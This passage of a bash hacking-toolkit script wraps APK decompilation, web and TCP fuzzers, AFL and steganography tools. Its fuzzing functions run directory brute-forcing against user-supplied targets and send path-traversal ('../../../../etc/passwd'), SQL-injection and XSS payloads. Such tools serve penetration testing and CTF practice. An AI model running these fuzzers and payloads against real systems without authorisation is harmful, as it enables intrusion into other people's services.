                if [[ -f "$dbg_binary" ]]; then
                    edb --run "$dbg_binary" &
                else
                    edb &
                fi
            else
                warning "edb tidak tersedia. Install: apt install edb-debugger"
            fi
            ;;
    esac
    pause
}

run_apktool() {
    banner
    header "APKTOOL — Decompile & Analyze APK Files"
    echo ""
    install_if_missing "apktool"

    echo -ne "${GREEN}[→]${NC} Path to APK file: "
    read -r apk_path
    [[ -z "$apk_path" || ! -f "$apk_path" ]] && { warning "File APK gak ditemukan!"; pause; return; }

    local out_dir="$BH_DIR/output/apk_decompile_$(date +%Y%m%d_%H%M%S)"
    mkdir -p "$out_dir"

    echo ""
    echo -e "${YELLOW}1) Decompile APK (full)${NC}"
    echo -e "${YELLOW}2) Decompile only AndroidManifest.xml${NC}"
    echo -e "${YELLOW}3) APK info / cert check${NC}"
    echo ""

    if command -v apktool &>/dev/null; then
        echo -ne "${GREEN}[→]${NC} Pilih: "
        read -r apk_choice

        case $apk_choice in
            1)
                info "Decompiling APK..."
                apktool d -f "$apk_path" -o "$out_dir/source" 2>/dev/null
                if [[ $? -eq 0 ]]; then
                    success "APK decompiled: $out_dir/source"
                    echo ""
                    echo -e "${YELLOW}Directory structure:${NC}"
                    ls -la "$out_dir/source/" | head -20
                    echo ""
                    echo -e "${YELLOW}Smali files: $(find "$out_dir/source" -name "*.smali" 2>/dev/null | wc -l)${NC}"
                else
                    error "Gagal decompile APK"
                fi
                ;;
            2)
                info "Extracting AndroidManifest.xml..."
                apktool d -f -s "$apk_path" -o "$out_dir/manifest_only" 2>/dev/null
                if [[ -f "$out_dir/manifest_only/AndroidManifest.xml" ]]; then
                    success "AndroidManifest.xml extracted!"
                    echo ""
                    echo -e "${YELLOW}══════ ANDROID MANIFEST ══════${NC}"
                    cat "$out_dir/manifest_only/AndroidManifest.xml" | head -100
                    echo ""
                    echo -e "${YELLOW}Permissions:${NC}"
                    grep -oP 'android:name="\K[^"]+' "$out_dir/manifest_only/AndroidManifest.xml" 2>/dev/null | grep -i "permission" | sort -u
                fi
                ;;
            3)
                info "APK info..."
                echo ""
                echo -e "${YELLOW}File size:${NC} $(ls -lh "$apk_path" | awk '{print $5}')"
                unzip -l "$apk_path" 2>/dev/null | head -30
                echo ""
                echo -e "${YELLOW}Certificate:${NC}"
                unzip -p "$apk_path" META-INF/*.RSA 2>/dev/null | keytool -printcert 2>/dev/null
                ;;
        esac
    else
        warning "apktool tidak tersedia. Install: apt install apktool"
        echo ""
        # Fallback: basic zip analysis
        info "Fallback: unzip analysis..."
        unzip -l "$apk_path" 2>/dev/null | head -30
    fi

    echo ""
    echo -e "${YELLOW}Recompile dengan: apktool b $out_dir/source -o patched.apk${NC}"
    echo -e "${YELLOW}Sign APK: jarsigner -keystore my.keystore patched.apk alias${NC}"
    pause
}

# ══════════════════════════════════════════════════════════════
# CAT 14: FUZZING
# ══════════════════════════════════════════════════════════════
show_hacker_cat14() {
    while true; do
        banner
        header " CAT 14 — FUZZING (5 tools)"
        echo ""
        echo -e "${RED}  1)${NC} Fuzzing Suite      — Launch wfuzz/ffuf for web fuzzing"
        echo -e "${RED}  2)${NC} Directory Fuzzer   — Brute-force directories and files"
        echo -e "${RED}  3)${NC} Parameter Fuzzer   — Fuzz URL parameters"
        echo -e "${RED}  4)${NC} Custom Fuzzer      — Custom Python fuzzer script"
        echo -e "${RED}  5)${NC} AFL Launcher       — Launch AFL (American Fuzzy Lop)"
        echo ""
        echo -e "${YELLOW}  0)${NC} BACK"
        echo -e "${RED} 00)${NC} EXIT"
        echo ""
        echo -ne "${RED}[>]${NC} Pilih tools: "
        read -r tool_choice

        case $tool_choice in
            1) run_fuzzing_suite ;;
            2) run_directory_fuzzer ;;
            3) run_parameter_fuzzer ;;
            4) run_custom_fuzzer ;;
            5) run_afl_launcher ;;
            0) break ;;
            00) confirm_exit ;;
            *) warning "Pilihan gak ada!"; sleep 1 ;;
        esac
    done
}

run_fuzzing_suite() {
    banner
    header "FUZZING SUITE — Web Fuzzing with wfuzz/ffuf"
    echo ""
    echo -ne "${GREEN}[→]${NC} Target URL (contoh: http://target.com/FUZZ): "
    read -r fuzz_url
    [[ -z "$fuzz_url" ]] && { warning "Batal"; pause; return; }

    echo -ne "${GREEN}[→]${NC} Wordlist path (default: /usr/share/wordlists/dirb/common.txt): "
    read -r fuzz_wordlist
    [[ -z "$fuzz_wordlist" ]] && fuzz_wordlist="/usr/share/wordlists/dirb/common.txt"

    echo ""
    echo -e "${YELLOW}Pilih tool:${NC}"
    echo "  1) ffuf — fast web fuzzer"
    echo "  2) wfuzz — web fuzzer"
    echo "  3) dirb — directory brute force"
    echo "  4) gobuster — directory/file busting"
    echo ""
    echo -ne "${GREEN}[→]${NC} Pilih: "
    read -r fuzz_tool

    if [[ ! -f "$fuzz_wordlist" ]]; then
        warning "Wordlist $fuzz_wordlist not found, using internal small list"
        fuzz_wordlist="/tmp/fs_fuzz_words.txt"
        for w in admin login config backup test dev api v1 v2 static assets images css js uploads downloads private include src lib data logs tmp; do
            echo "$w" >> "$fuzz_wordlist"
        done
    fi

    case $fuzz_tool in
        1)
            install_if_missing "ffuf"
            if command -v ffuf &>/dev/null; then
                info "Running ffuf... (Ctrl+C to stop)"
                ffuf -u "$fuzz_url" -w "$fuzz_wordlist" -mc 200,204,301,302,403 -t 50 2>/dev/null
            else
                warning "ffuf not available"
            fi
            ;;
        2)
            install_if_missing "wfuzz"
            if command -v wfuzz &>/dev/null; then
                info "Running wfuzz..."
                wfuzz -c -w "$fuzz_wordlist" --hc 404 "$fuzz_url" 2>/dev/null
            else
                warning "wfuzz not available"
            fi
            ;;
        3)
            install_if_missing "dirb"
            if command -v dirb &>/dev/null; then
                info "Running dirb..."
                dirb "$(echo "$fuzz_url" | sed 's|/FUZZ.*||')" "$fuzz_wordlist" 2>/dev/null
            else
                warning "dirb not available"
            fi
            ;;
        4)
            install_if_missing "gobuster"
            if command -v gobuster &>/dev/null; then
                local base_url=$(echo "$fuzz_url" | sed 's|/FUZZ.*||')
                info "Running gobuster dir on $base_url..."
                gobuster dir -u "$base_url" -w "$fuzz_wordlist" -t 50 2>/dev/null
            else
                warning "gobuster not available"
            fi
            ;;
    esac
    pause
}

run_directory_fuzzer() {
    banner
    header "DIRECTORY FUZZER — Brute-force Directories and Files"
    echo ""
    echo -ne "${GREEN}[→]${NC} Target URL (contoh: http://target.com): "
    read -r dir_url
    [[ -z "$dir_url" ]] && { warning "Batal"; pause; return; }

    echo -ne "${GREEN}[→]${NC} Ekstensi (pisah koma, default: php,html,txt,bak): "
    read -r dir_ext
    [[ -z "$dir_ext" ]] && dir_ext="php,html,txt,bak,zip,tar.gz,sql,json,xml,asp,aspx,jsp"

    echo -ne "${GREEN}[→]${NC} Wordlist path: "
    read -r dir_wl
    [[ -z "$dir_wl" ]] && dir_wl="/usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt"
    [[ ! -f "$dir_wl" ]] && dir_wl="/usr/share/wordlists/dirb/common.txt"
    [[ ! -f "$dir_wl" ]] && {
        warning "Wordlist not found, generating internal list"
        dir_wl="/tmp/fs_dir_words.txt"
        for w in admin administrator backup www root home user users data config configuration wp-content wp-admin uploads downloads images img css js includes lib src tmp log logs private test dev api v1 v2 app assets static files public server panel cgi-bin; do
            echo "$w" >> "$dir_wl"
        done
    }

    install_if_missing "ffuf"
    if command -v ffuf &>/dev/null; then
        info "Fuzzing directories on $dir_url..."
        echo -e "${YELLOW}Extensions: $dir_ext${NC}"
        echo ""
        ffuf -u "$dir_url/FUZZ" -w "$dir_wl" -e ".${dir_ext//,/, .}" -mc 200,204,301,302,403,500 -t 50 -c 2>/dev/null
    else
        # Python fallback
        info "Using Python fallback directory fuzzer..."
        python3 -c "
import urllib.request, sys, os
url = '$dir_url'
extensions = '$dir_ext'.split(',')
wordlist = '$dir_wl'
if not os.path.exists(wordlist):
    print('Wordlist not found')
    sys.exit(1)
with open(wordlist) as f:
    for line in f:
        path = line.strip()
        if not path or path.startswith('#'):
            continue
        for ext in [''] + ['.' + e for e in extensions]:
            full_url = url.rstrip('/') + '/' + path + ext
            try:
                req = urllib.request.Request(full_url, method='HEAD')
                resp = urllib.request.urlopen(req, timeout=3)
                print(f'[{resp.status}] {full_url}')
            except:
                pass
" 2>/dev/null
    fi
    pause
}

run_parameter_fuzzer() {
    banner
    header "PARAMETER FUZZER — Fuzz URL Parameters"
    echo ""
    echo -ne "${GREEN}[→]${NC} Target URL (contoh: http://target.com/page.php): "
    read -r param_url
    [[ -z "$param_url" ]] && { warning "Batal"; pause; return; }

    echo -ne "${GREEN}[→]${NC} Parameter name (default: id): "
    read -r param_name
    [[ -z "$param_name" ]] && param_name="id"

    echo -ne "${GREEN}[→]${NC} Parameter values wordlist: "
    read -r param_wl
    [[ -z "$param_wl" ]] && param_wl="/usr/share/wordlists/wfuzz/Injections/All_attack.txt"
    [[ ! -f "$param_wl" ]] && {
        param_wl="/tmp/fs_param_words.txt"
        for v in 1 0 -1 true false admin root test 1,1 1=1 "' OR '1'='1" "${param_name}" null None; do
            echo "$v" >> "$param_wl"
        done
    }

    echo ""
    echo -e "${YELLOW}1) Fuzz parameter values${NC}"
    echo -e "${YELLOW}2) Fuzz for hidden parameters${NC}"
    echo ""
    echo -ne "${GREEN}[→]${NC} Pilih: "
    read -r param_mode

    case $param_mode in
        1)
            info "Fuzzing $param_name parameter on $param_url..."
            install_if_missing "ffuf"
            if command -v ffuf &>/dev/null; then
                ffuf -u "${param_url}?${param_name}=FUZZ" -w "$param_wl" -mc all -c 2>/dev/null
            else
                python3 -c "
import urllib.request, sys, os
url = '$param_url'
param = '$param_name'
wl = '$param_wl'
if os.path.exists(wl):
    with open(wl) as f:
        for line in f:
            val = line.strip()
            if not val: continue
            full = url + ('?' if '?' not in url else '&') + param + '=' + val
            try:
                req = urllib.request.Request(full)
                resp = urllib.request.urlopen(req, timeout=3)
                print(f'[{resp.status}] {full}')
            except urllib.error.HTTPError as e:
                if e.code not in [404]:
                    print(f'[{e.code}] {full}')
            except: pass
" 2>/dev/null
            fi
            ;;
        2)
            info "Fuzzing for hidden parameters using common names..."
            local common_params="/tmp/fs_common_params.txt"
            for p in id page user admin cmd action mode method token key api debug test lang ref view do op process file path dir; do
                echo "$p" >> "$common_params"
            done
            python3 -c "
import urllib.request, sys
url = '$param_url'
with open('$common_params') as f:
    for line in f:
        p = line.strip()
        if not p: continue
        full = url + ('?' if '?' not in url else '&') + p + '=test'
        try:
            req = urllib.request.Request(full)
            resp = urllib.request.urlopen(req, timeout=3)
            print(f'[{resp.status}] Found param: {p} -> {full}')
        except urllib.error.HTTPError as e:
            if e.code != 404:
                print(f'[{e.code}] Maybe: {p}')
        except: pass
" 2>/dev/null
            ;;
    esac
    pause
}

run_custom_fuzzer() {
    banner
    header "CUSTOM FUZZER — Python-based Custom Fuzzer Script"
    echo ""
    echo -ne "${GREEN}[→]${NC} Target URL/IP: "
    read -r custom_target
    [[ -z "$custom_target" ]] && { warning "Batal"; pause; return; }

    echo -ne "${GREEN}[→]${NC} Port (default: 80): "
    read -r custom_port
    [[ -z "$custom_port" ]] && custom_port="80"

    echo ""
    echo -e "${YELLOW}Pilih fuzzer type:${NC}"
    echo "  1) HTTP Fuzzer (common paths/params)"
    echo "  2) TCP Socket Fuzzer (send payloads to port)"
    echo "  3) Generate custom fuzzer script"
    echo ""
    echo -ne "${GREEN}[→]${NC} Pilih: "
    read -r cust_choice

    local out_dir="$BH_DIR/output/fuzzers"
    mkdir -p "$out_dir"

    case $cust_choice in
        1)
            cat > "$out_dir/http_fuzzer.py" << 'PYEOF'
#!/usr/bin/env python3
import urllib.request, urllib.error, sys, os
target = sys.argv[1] if len(sys.argv) > 1 else 'http://localhost'
port = sys.argv[2] if len(sys.argv) > 2 else '80'
wordlist = sys.argv[3] if len(sys.argv) > 3 else '/usr/share/wordlists/dirb/common.txt'
base = f"{target}:{port}"
payloads = ['admin', 'login', 'config', 'backup', 'test', 'api', 'admin.php', 'config.php', 'admin/']
if os.path.exists(wordlist):
    with open(wordlist) as f:
        payloads = [l.strip() for l in f if l.strip() and not l.startswith('#')]
for p in payloads[:500]:
    url = f"{base}/{p}"
    try:
        req = urllib.request.Request(url)
        resp = urllib.request.urlopen(req, timeout=3)
        print(f"[{resp.status}] {url}")
    except urllib.error.HTTPError as e:
        if e.code not in [404]:
            print(f"[{e.code}] {url}")
    except: pass
PYEOF
            chmod +x "$out_dir/http_fuzzer.py"
            success "HTTP fuzzer: $out_dir/http_fuzzer.py"
            echo -e "${YELLOW}Usage: python3 $out_dir/http_fuzzer.py $custom_target $custom_port${NC}"
            echo ""
            if confirm "Run now?"; then
                python3 "$out_dir/http_fuzzer.py" "$custom_target" "$custom_port"
            fi
            ;;
        2)
            cat > "$out_dir/tcp_fuzzer.py" << 'PYEOF'
#!/usr/bin/env python3
import socket, sys
target = sys.argv[1] if len(sys.argv) > 1 else '127.0.0.1'
port = int(sys.argv[2]) if len(sys.argv) > 2 else 80
payloads = [
    b'A' * 100, b'A' * 1000, b'A' * 10000,
    b'%s%s%s%s%s', b'../../../../etc/passwd',
    b'<script>alert(1)</script>', b"' OR '1'='1",
    b'GET / HTTP/1.1\r\nHost: test\r\n\r\n',
    b'\x00\x00\x00\x00', b'\xff\xff\xff\xff',
]
print(f"[*] Fuzzing {target}:{port} with {len(payloads)} payloads...")
for i, pay in enumerate(payloads):
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(3)
        s.connect((target, port))
        s.send(pay)
        try:
            resp = s.recv(1024)
            print(f"[{i+1}] Sent {len(pay)} bytes, got {len(resp)} bytes back")
        except:
            print(f"[{i+1}] Sent {len(pay)} bytes, no response (crashed?)")
        s.close()
    except Exception as e:
        print(f"[{i+1}] Error: {e}")
print("[*] Fuzzing complete")
PYEOF
            chmod +x "$out_dir/tcp_fuzzer.py"
            success "TCP fuzzer: $out_dir/tcp_fuzzer.py"
            echo -e "${YELLOW}Usage: python3 $out_dir/tcp_fuzzer.py $custom_target $custom_port${NC}"
            echo ""
            if confirm "Run now?"; then
                python3 "$out_dir/tcp_fuzzer.py" "$custom_target" "$custom_port"
            fi
            ;;
        3)
            cat > "$out_dir/custom_fuzzer_template.py" << 'PYEOF'
#!/usr/bin/env python3
# BlackHelix Tools — Custom Fuzzer Template
import sys, os, urllib.request, urllib.error

TARGET = sys.argv[1] if len(sys.argv) > 1 else "http://target.com"
WORDLIST = sys.argv[2] if len(sys.argv) > 2 else "wordlist.txt"

def fuzz(url, word):
    """Custom fuzz logic — edit this function"""
    full_url = f"{url}/{word}"
    try:
        req = urllib.request.Request(full_url)
        resp = urllib.request.urlopen(req, timeout=5)
        return resp.status, len(resp.read())
    except urllib.error.HTTPError as e:
        return e.code, 0
    except:
        return None, 0

def main():
    if not os.path.exists(WORDLIST):
        print(f"Wordlist not found: {WORDLIST}")
        sys.exit(1)
    with open(WORDLIST) as f:
        for line in f:
            word = line.strip()
            if not word or word.startswith('#'):
                continue
            status, size = fuzz(TARGET, word)
            if status and status != 404:
                print(f"[{status}] {word} (size: {size})")

if __name__ == "__main__":
    main()
PYEOF
            chmod +x "$out_dir/custom_fuzzer_template.py"
            success "Custom fuzzer template: $out_dir/custom_fuzzer_template.py"
            echo -e "${YELLOW}Edit and run:${NC}"
            echo "  nano $out_dir/custom_fuzzer_template.py"
            echo "  python3 $out_dir/custom_fuzzer_template.py http://target wordlist.txt"
            ;;
    esac
    pause
}

run_afl_launcher() {
    banner
    header "AFL LAUNCHER — American Fuzzy Lop"
    echo ""
    install_if_missing "afl++"

    echo -ne "${GREEN}[→]${NC} Path to target binary: "
    read -r afl_binary
    [[ -z "$afl_binary" ]] && { warning "Batal"; pause; return; }
    [[ ! -f "$afl_binary" ]] && { warning "Binary gak ditemukan!"; pause; return; }

    echo -ne "${GREEN}[→]${NC} Path to input seeds (directory): "
    read -r afl_input
    [[ -z "$afl_input" ]] && afl_input="/tmp/afl_input"
    mkdir -p "$afl_input"

    echo -ne "${GREEN}[→]${NC} Path to output results (directory): "
    read -r afl_output
    [[ -z "$afl_output" ]] && afl_output="/tmp/afl_output"

    echo -ne "${GREEN}[→]${NC} Arguments for binary (use @@ for file placeholder): "
    read -r afl_args

    echo ""
    echo -e "${YELLOW}1) Quick test (10 sec timeout)${NC}"
    echo -e "${YELLOW}2) Normal fuzzing${NC}"
    echo -e "${YELLOW}3) Run with timeout limit${NC}"
    echo ""
    echo -ne "${GREEN}[→]${NC} Pilih: "
    read -r afl_mode

    # Create seed if empty
    if [[ -z "$(ls -A "$afl_input" 2>/dev/null)" ]]; then
        info "Creating seed input..."
        echo "test" > "$afl_input/seed1.txt"
        echo "AAAA" > "$afl_input/seed2.txt"
        echo "12345" > "$afl_input/seed3.txt"
    fi

    if command -v afl-fuzz &>/dev/null; then
        # Try to set core pattern
        echo core > /proc/sys/kernel/core_pattern 2>/dev/null

        case $afl_mode in
            1)
                info "Running AFL quick test..."
                timeout 10 afl-fuzz -i "$afl_input" -o "$afl_output" -t 1000 "$afl_binary" $afl_args 2>/dev/null || \
                echo -e "${YELLOW}AFL selesai atau timeout. Cek hasil: ls $afl_output${NC}"
                ;;
            2)
                info "Running AFL... (Ctrl+C to stop)"
                echo -e "${YELLOW}Monitor: watch -n 1 'ls $afl_output/default/crashes/'${NC}"
                afl-fuzz -i "$afl_input" -o "$afl_output" "$afl_binary" $afl_args 2>/dev/null
                ;;
            3)
                info "Running AFL with CPU limit..."
                afl-fuzz -i "$afl_input" -o "$afl_output" -t 5000 -m 500 "$afl_binary" $afl_args 2>/dev/null
                ;;
        esac

        echo ""
        if [[ -d "$afl_output/default/crashes" ]]; then
            local crash_count=$(ls "$afl_output/default/crashes/" 2>/dev/null | wc -l)
            echo -e "${RED}Crashes found: $crash_count${NC}"
            ls -la "$afl_output/default/crashes/" 2>/dev/null | head -10
        fi
    else
        warning "AFL tidak terinstall. Install: apt install afl++"
        echo ""
        echo -e "${YELLOW}Manual AFL usage:${NC}"
        echo "  afl-gcc -o fuzz_target target.c  # Compile with AFL"
        echo "  afl-fuzz -i input_dir -o output_dir ./fuzz_target"
    fi
    pause
}

# ══════════════════════════════════════════════════════════════
# CAT 15: STEGANOGRAPHY
# ══════════════════════════════════════════════════════════════
show_hacker_cat15() {
    while true; do
        banner
        header " CAT 15 — STEGANOGRAPHY (4 tools)"
        echo ""
        echo -e "${RED}  1)${NC} Image Stego       — Hide/extract data in images"
        echo -e "${RED}  2)${NC} Audio Stego       — Hide/extract data in audio files"
        echo -e "${RED}  3)${NC} Extract All       — Try multiple stego techniques"
        echo -e "${RED}  4)${NC} File Signature Analysis — Check file headers/signatures"
        echo ""
        echo -e "${YELLOW}  0)${NC} BACK"
        echo -e "${RED} 00)${NC} EXIT"
        echo ""
        echo -ne "${RED}[>]${NC} Pilih tools: "
        read -r tool_choice

        case $tool_choice in
            1) run_image_stego ;;
            2) run_audio_stego ;;
            3) run_extract_all ;;
            4) run_file_signature ;;
            0) break ;;
            00) confirm_exit ;;
            *) warning "Pilihan gak ada!"; sleep 1 ;;
        esac
    done
}

run_image_stego() {
    banner
    header "IMAGE STEGO — Hide & Extract Data in Images"
    echo ""
    install_if_missing "steghide"
    install_if_missing "imagemagick"

    echo "  1) Hide data in image"
    echo "  2) Extract data from image"
    echo "  3) LSB analysis (zsteg)"
    echo "  4) Compare original vs modified"
    echo ""
    echo -ne "${GREEN}[→]${NC} Pilih: "
    read -r img_choice

    case $img_choice in
        1)
            echo -ne "${GREEN}[→]${NC} Path image (cover): "
            read -r cover_img
            echo -ne "${GREEN}[→]${NC} Path file rahasia: "
            read -r secret_file
            echo -ne "${GREEN}[→]${NC} Password: "
            read -rs steg_pass
            echo ""
            [[ ! -f "$cover_img" || ! -f "$secret_file" ]] && { warning "File gak ditemukan!"; pause; return; }
            [[ -z "$steg_pass" ]] && steg_pass="fsociety"
            steghide embed -cf "$cover_img" -ef "$secret_file" -p "$steg_pass" -f 2>/dev/null
            if [[ $? -eq 0 ]]; then
                success "Data hidden in $cover_img!"
                echo -e "${YELLOW}Extract: steghide extract -sf $cover_img -p '$steg_pass'${NC}"
            else
                error "Gagal. Mungkin image terlalu kecil atau format gak didukung"
            fi
            ;;
        2)
            echo -ne "${GREEN}[→]${NC} Path image with hidden data: "
            read -r stego_img
            echo -ne "${GREEN}[→]${NC} Password: "
            read -rs steg_pass
            echo ""
            [[ ! -f "$stego_img" ]] && { warning "File gak ditemukan!"; pause; return; }
            [[ -z "$steg_pass" ]] && steg_pass="fsociety"
            steghide extract -sf "$stego_img" -p "$steg_pass" -f 2>/dev/null
            if [[ $? -eq 0 ]]; then
                success "Data extracted!"
            else
                error "Gagal extract. Salah password? Atau gak ada data?"
                info "Coba dengan password kosong..."
                steghide extract -sf "$stego_img" -p "" -f 2>/dev/null || warning "Tetep gagal"
            fi
            ;;
        3)
            echo -ne "${GREEN}[→]${NC} Path image: "
            read -r lsb_img
            [[ ! -f "$lsb_img" ]] && { warning "File gak ditemukan!"; pause; return; }
            if command -v zsteg &>/dev/null; then
                info "Running LSB analysis with zsteg..."
                zsteg -a "$lsb_img" 2>/dev/null
            else
                warning "zsteg tidak tersedia. Install: gem install zsteg"
                info "Menggunakan python untuk LSB detection..."
                python3 -c "
from PIL import Image
import sys
try:
    img = Image.open('$lsb_img')
    pixels = list(img.getdata())
    lsb_data = ''
    for i in range(min(100, len(pixels))):
        pixel = pixels[i]
        if isinstance(pixel, int):
            lsb_data += str(pixel & 1)
        else:
            for ch in pixel[:3]:
                lsb_data += str(ch & 1)
    print(f'First 100 pixels LSB: {lsb_data[:80]}...')
except Exception as e:
    print(f'Error: {e}')
" 2>/dev/null || warning "Butuh: pip install Pillow"
            fi
            ;;
        4)
            echo -ne "${GREEN}[→]${NC} Path original image: "
            read -r orig_img
            echo -ne "${GREEN}[→]${NC} Path modified image: "
            read -r mod_img
            [[ ! -f "$orig_img" || ! -f "$mod_img" ]] && { warning "File gak ditemukan!"; pause; return; }
            info "Comparing files..."
            echo -e "${YELLOW}Original size:${NC} $(wc -c < "$orig_img") bytes"
            echo -e "${YELLOW}Modified size:${NC} $(wc -c < "$mod_img") bytes"
            echo ""
            if command -v compare &>/dev/null; then
                compare "$orig_img" "$mod_img" "/tmp/stego_diff.png" 2>/dev/null
                success "Difference image: /tmp/stego_diff.png"
            fi
            python3 -c "
with open('$orig_img', 'rb') as f1, open('$mod_img', 'rb') as f2:
    d1, d2 = f1.read(), f2.read()
    diff = sum(1 for a, b in zip(d1, d2) if a != b)
    print(f'Bytes berbeda: {diff} / {min(len(d1), len(d2))}')
" 2>/dev/null
            ;;
    esac
    pause
}

run_audio_stego() {
    banner
    header "AUDIO STEGO — Hide & Extract Data in Audio Files"
    echo ""
    install_if_missing "sox"

    echo "  1) Hide data in WAV audio"
    echo "  2) Extract data from WAV audio"
    echo "  3) Spectrogram analysis (visual)"
    echo "  4) Audio metadata analysis"
    echo ""
    echo -ne "${GREEN}[→]${NC} Pilih: "
    read -r aud_choice

    case $aud_choice in
        1)
            echo -ne "${GREEN}[→]${NC} Path WAV audio file: "
            read -r wav_file
            echo -ne "${GREEN}[→]${NC} Path file rahasia: "
            read -r secret_file
            echo -ne "${GREEN}[→]${NC} Output WAV file: "
            read -r out_wav
            [[ -z "$out_wav" ]] && out_wav="${wav_file%.wav}_stego.wav"
            [[ ! -f "$wav_file" || ! -f "$secret_file" ]] && { warning "File gak ditemukan!"; pause; return; }
            # Simple LSB audio stego
            info "Hiding data in audio (LSB method)..."
            python3 -c "
import sys, wave, struct
wav = wave.open('$wav_file', 'rb')
frames = bytearray(wav.readframes(wav.getnframes()))
secret = open('$secret_file', 'rb').read()
# Add length prefix
secret_len = len(secret)
payload = secret_len.to_bytes(4, 'big') + secret
if len(payload) * 8 > len(frames):
    print('ERROR: Audio too small for payload')
    sys.exit(1)
for i in range(len(payload)):
    for bit in range(8):
        frames[i*8+bit] = (frames[i*8+bit] & 0xFE) | ((payload[i] >> bit) & 1)
wav2 = wave.open('$out_wav', 'wb')
wav2.setparams(wav.getparams())
wav2.writeframes(bytes(frames))
wav.close()
wav2.close()
print(f'SUCCESS: Data hidden in $out_wav')
print(f'Payload: {secret_len} bytes hidden in {len(frames)} audio frames')
" 2>/dev/null || warning "Python script error. Install: pip install Pillow gak diperlukan"
            if [[ -f "$out_wav" ]]; then
                success "Audio stego file: $out_wav"
            fi
            ;;
        2)
            echo -ne "${GREEN}[→]${NC} Path WAV audio with hidden data: "
            read -r stego_wav
            echo -ne "${GREEN}[→]${NC} Output extracted file: "
            read -r extract_out
            [[ -z "$extract_out" ]] && extract_out="extracted_data.bin"
            [[ ! -f "$stego_wav" ]] && { warning "File gak ditemukan!"; pause; return; }
            info "Extracting data from audio..."
            python3 -c "
import sys, wave
wav = wave.open('$stego_wav', 'rb')
frames = bytearray(wav.readframes(wav.getnframes()))
if len(frames) < 32:
    print('ERROR: Audio too small')
    sys.exit(1)
# Read length prefix (first 4 bytes = 32 bits)
secret_len = 0
for bit in range(32):
    secret_len |= (frames[bit] & 1) << bit
if secret_len <= 0 or secret_len * 8 > len(frames) - 32:
    print(f'No valid data found (len={secret_len})')
    sys.exit(1)
# Extract payload
secret = bytearray()
for i in range(secret_len):
    byte_val = 0
    for bit in range(8):
        idx = 32 + i * 8 + bit
        byte_val |= (frames[idx] & 1) << bit
    secret.append(byte_val)
with open('$extract_out', 'wb') as f:
    f.write(secret)
print(f'SUCCESS: Extracted {secret_len} bytes to $extract_out')
" 2>/dev/null
            if [[ -f "$extract_out" && $(stat -c%s "$extract_out" 2>/dev/null) -gt 0 ]]; then
                success "Data extracted: $extract_out"
                file "$extract_out"
            else
                warning "Gagal extract data (mungkin bukan LSB stego)"
            fi
            ;;
        3)
            echo -ne "${GREEN}[→]${NC} Path audio file: "
            read -r spec_audio
            [[ ! -f "$spec_audio" ]] && { warning "File gak ditemukan!"; pause; return; }
            if command -v audacity &>/dev/null; then
                info "Launching Audacity for spectrogram analysis..."
                audacity "$spec_audio" &
            elif command -v sox &>/dev/null; then
                info "Generating spectrogram with sox..."
                local spec_out="/tmp/spectrogram_$(date +%s).png"
                sox "$spec_audio" -n spectrogram -o "$spec_out" 2>/dev/null || sox "$spec_audio" -n spectrogram 2>/dev/null
                if [[ -f "$spec_out" ]]; then
                    success "Spectrogram saved: $spec_out"
                fi
                echo -e "${YELLOW}Gunakan: display $spec_out${NC} (ImageMagick)"
            else
                warning "sox tidak tersedia. Install: apt install sox"
                python3 -c "
import sys, wave, struct, os
f = wave.open('$spec_audio', 'rb')
print(f'Audio params:')
print(f'  Channels: {f.getnchannels()}')
print(f'  Sample width: {f.getsampwidth()} bytes')
print(f'  Frame rate: {f.getframerate()} Hz')
print(f'  Frames: {f.getnframes()}')
print(f'  Duration: {f.getnframes()/f.getframerate():.2f} sec')
frames = f.readframes(min(1000, f.getnframes()))
print(f'  First frames hex: {frames[:32].hex()}')
f.close()
" 2>/dev/null
            fi
            ;;
        4)
            echo -ne "${GREEN}[→]${NC} Path audio file: "
            read -r meta_audio
            [[ ! -f "$meta_audio" ]] && { warning "File gak ditemukan!"; pause; return; }
            echo -e "${YELLOW}══════ AUDIO METADATA ══════${NC}"
            if command -v exiftool &>/dev/null; then
                exiftool "$meta_audio" 2>/dev/null
            elif command -v mediainfo &>/dev/null; then
                mediainfo "$meta_audio" 2>/dev/null
            else
                file "$meta_audio"
                echo ""
                ffprobe "$meta_audio" 2>/dev/null || echo "Install: apt install mediainfo"
            fi
            ;;
    esac
    pause
}

run_extract_all() {
    banner
    header "EXTRACT ALL — Multiple Stego Detection & Extraction"
    echo ""
    echo -ne "${GREEN}[→]${NC} Path file to analyze: "
    read -r stego_file
    [[ ! -f "$stego_file" ]] && { warning "File gak ditemukan!"; pause; return; }

    local out_dir="$BH_DIR/output/stego_extract_$(date +%Y%m%d_%H%M%S)"
    mkdir -p "$out_dir"

    echo ""
    echo -e "${YELLOW}══════ FILE INFO ══════${NC}"
    file "$stego_file"
    ls -lh "$stego_file"
    echo ""

    # Method 1: Check with steghide
    if command -v steghide &>/dev/null; then
        echo -e "${YELLOW}[1] Trying steghide (empty pass)...${NC}"
        cp "$stego_file" "$out_dir/steghide_extracted" 2>/dev/null
        steghide extract -sf "$stego_file" -p "" -f -xf "$out_dir/steghide_extracted" 2>/dev/null
        if [[ -f "$out_dir/steghide_extracted" && $(stat -c%s "$out_dir/steghide_extracted" 2>/dev/null) -gt 0 ]]; then
            success "steghide: Data extracted!"
            cat "$out_dir/steghide_extracted"
        else
            echo -e "${DIM}  No data found with empty password${NC}"
        fi
    fi

    # Method 2: Strings analysis
    echo ""
    echo -e "${YELLOW}[2] Suspicious strings in file...${NC}"
    strings "$stego_file" | grep -Ei "flag|secret|hidden|password|key|http|ftp|@|passwd|shadow" | head -20

    # Method 3: Hex signature check
    echo ""
    echo -e "${YELLOW}[3] Trailing data after file footer...${NC}"
    python3 -c "
with open('$stego_file', 'rb') as f:
    data = f.read()
# Check for data after image end markers
markers = [b'\\xff\\xd9', b'IEND', b'\\x00\\x00\\x00\\x00\\x00\\x00']
for m in markers:
    idx = data.rfind(m)
    if idx >= 0 and idx + len(m) < len(data) - 16:
        trailing = data[idx+len(m):]
        print(f'Trailing data after {m.hex()} ({len(trailing)} bytes): {trailing[:64].hex()}')
" 2>/dev/null

    # Method 4: Exif/metadata
    if command -v exiftool &>/dev/null; then
        echo ""
        echo -e "${YELLOW}[4] EXIF / metadata...${NC}"
        exiftool "$stego_file" 2>/dev/null | grep -v "File Size\|File Modification\|File Permissions\|File Type\|File Name\|Directory\|ExifTool" | head -20
    fi

    # Method 5: Binwalk
    if command -v binwalk &>/dev/null; then
        echo ""
